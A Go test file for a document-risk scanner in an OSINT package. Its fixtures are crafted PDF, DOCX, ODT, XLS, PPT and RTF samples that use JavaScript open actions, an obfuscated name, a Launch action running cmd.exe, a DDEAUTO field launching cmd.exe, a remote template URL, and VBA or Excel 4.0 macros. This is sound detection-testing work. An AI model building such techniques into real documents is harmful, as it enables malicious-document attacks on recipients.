package osint

import (
	"archive/zip"
	"bytes"
	"compress/zlib"
	"fmt"
	"strings"
	"testing"
)

func flate(s string) []byte {
	var b bytes.Buffer
	w := zlib.NewWriter(&b)
	w.Write([]byte(s))
	w.Close()
	return b.Bytes()
}

func pdfWith(objs ...string) []byte {
	var b bytes.Buffer
	b.WriteString("%PDF-1.7\n")
	for i, o := range objs {
		fmt.Fprintf(&b, "%d 0 obj\n%s\nendobj\n", i+1, o)
	}
	b.WriteString("trailer\n<< /Root 1 0 R >>\n%%EOF\n")
	return b.Bytes()
}

func stream(dict string, body []byte) string {
	return fmt.Sprintf("<< %s /Length %d >>\nstream\n%s\nendstream", dict, len(body), body)
}

func TestPDFRisks(t *testing.T) {
	js := "JavaScript: a reader may run it"
	auto := "acts by itself when opened"
	for name, c := range map[string]struct {
		pdf  []byte
		want []string
		not  []string
	}{
		"open action": {pdfWith("<< /Type /Catalog /OpenAction 2 0 R >>", "<< /S /JavaScript /JS (app.alert\\(1\\)) >>"), []string{js, auto}, nil},
		// a name written with #xx
		"escaped": {pdfWith("<< /Type /Catalog /Names << /J#61vaScript 2 0 R >> >>"), []string{js}, []string{auto}},
		// the action inside a compressed object stream
		"object stream": {pdfWith("<< /Type /Catalog >>", stream("/Type /ObjStm /N 1 /First 4 /Filter /FlateDecode", flate("3 0 << /S /Launch /F (cmd.exe) >>"))), []string{"a Launch action"}, nil},
		// the bytes of a picture are not a dictionary
		"in a picture":     {pdfWith("<< /Type /Catalog /OpenAction [3 0 R /Fit] >>", stream("/Subtype /Image /Filter /FlateDecode", flate("/JS /JavaScript /Launch"))), nil, []string{js, auto, "Launch"}},
		"raw stream bytes": {pdfWith(stream("/Length1 9", []byte("xx/JS yy /EmbeddedFiles"))), nil, []string{js, "embedded"}},
		"embedded file":    {pdfWith("<< /Type /Catalog /Names << /EmbeddedFiles 2 0 R >> >>", "<< /Type /Filespec /F (invoice.exe) /EF << /F 3 0 R >> >>"), []string{"embedded files", "names of the embedded files: invoice.exe"}, nil},
		"plain":            {pdfWith("<< /Type /Catalog /Pages 2 0 R /OpenAction [3 0 R /XYZ 0 0 0] >>"), nil, []string{js, auto}},
	} {
		got := strings.Join(DocRisks("a.pdf", c.pdf), "\n")
		for _, w := range c.want {
			if !strings.Contains(got, w) {
				t.Errorf("%s: no %q in\n%s", name, w, got)
			}
		}
		for _, w := range c.not {
			if strings.Contains(got, w) {
				t.Errorf("%s: %q in\n%s", name, w, got)
			}
		}
	}
}

func riskZip(files map[string]string) []byte {
	var b bytes.Buffer
	w := zip.NewWriter(&b)
	for n, s := range files {
		f, _ := w.Create(n)
		f.Write([]byte(s))
	}
	w.Close()
	return b.Bytes()
}

func TestZipDocRisks(t *testing.T) {
	rels := `<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://203.0.113.9/t.dotm" TargetMode="External"/>` +
		`<Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://example.com/" TargetMode="External"/></Relationships>`
	got := strings.Join(DocRisks("a.docx", riskZip(map[string]string{"word/document.xml": `<w:document><w:r><w:instrText xml:space="preserve"> DDEAUTO c:\\windows\\system32\\cmd.exe "/k calc" </w:instrText></w:r></w:document>`, "word/_rels/settings.xml.rels": rels, "word/vbaProject.bin": "x"})), "\n")
	for _, w := range []string{"VBA macros (word/vbaProject.bin)", "a DDE field", "a template loaded from outside", "http://203.0.113.9/t.dotm"} {
		if !strings.Contains(got, w) {
			t.Errorf("no %q in\n%s", w, got)
		}
	}
	if strings.Contains(got, "example.com") {
		t.Errorf("a plain link reported:\n%s", got)
	}
	// a plain document: a field that only says the page number
	if got := DocRisks("a.docx", riskZip(map[string]string{"word/document.xml": `<w:document><w:fldSimple w:instr=" PAGE "/><w:t>DDE is a protocol</w:t></w:document>`})); len(got) != 0 {
		t.Errorf("plain: %q", got)
	}
	// OpenDocument: a chart is no OLE object, a Basic module is a macro
	if got := DocRisks("a.odt", riskZip(map[string]string{"content.xml": `<draw:object xlink:href="./Object 1"/>`, "Object 1/content.xml": "<chart/>"})); len(got) != 0 {
		t.Errorf("a chart: %q", got)
	}
	if got := strings.Join(DocRisks("a.odt", riskZip(map[string]string{"content.xml": "<x/>", "Basic/Standard/Module1.xml": "<script:module/>"})), "\n"); !strings.Contains(got, "OpenDocument macros") {
		t.Errorf("Basic: %q", got)
	}
}

func TestOLEAndRTFRisks(t *testing.T) {
	ole := "\xD0\xCF\x11\xE0\xA1\xB1\x1A\xE1"
	if got := DocRisks("a.doc", []byte(ole+"....."+string(utf16le("_VBA_PROJECT")))); len(got) != 1 || !strings.Contains(got[0], "VBA macros") {
		t.Errorf("doc: %q", got)
	}
	if got := DocRisks("a.ppt", []byte(ole+"..\x1F\x00\xFF\x03\x14\x00\x00\x00\x02\x00\x00\x04\x0C\x00\x00\x00..")); len(got) != 1 || !strings.Contains(got[0], "VBA macros") {
		t.Errorf("ppt: %q", got)
	}
	// BOUNDSHEET: length 14 = 8 + 6 characters, type 1 (macro sheet), "Macro1"
	sheet := "\x85\x00\x0E\x00\x00\x10\x00\x00\x00\x01\x06\x00Macro1"
	if got := DocRisks("a.xls", []byte(ole+string(utf16le("Workbook"))+sheet)); len(got) != 1 || !strings.Contains(got[0], "Excel 4.0 macro sheets (1)") {
		t.Errorf("xls: %q", got)
	}
	// a worksheet (type 0), and a length that does not fit
	if got := DocRisks("a.xls", []byte(ole+string(utf16le("Workbook"))+"\x85\x00\x0E\x00\x00\x10\x00\x00\x00\x00\x06\x00Sheet1"+"\x85\x00\x40\x00\x00\x10\x00\x00\x00\x01\x06\x00Macro1")); len(got) != 0 {
		t.Errorf("no macro sheet: %q", got)
	}
	if got := DocRisks("a.rtf", []byte(`{\rtf1 {\object\objemb\objupdate{\*\objdata 0105}}}`)); len(got) != 1 || !strings.Contains(got[0], "objupdate") {
		t.Errorf("rtf: %q", got)
	}
	if got := DocRisks("a.rtf", []byte(`{\rtf1 plain text}`)); len(got) != 0 {
		t.Errorf("plain rtf: %q", got)
	}
}
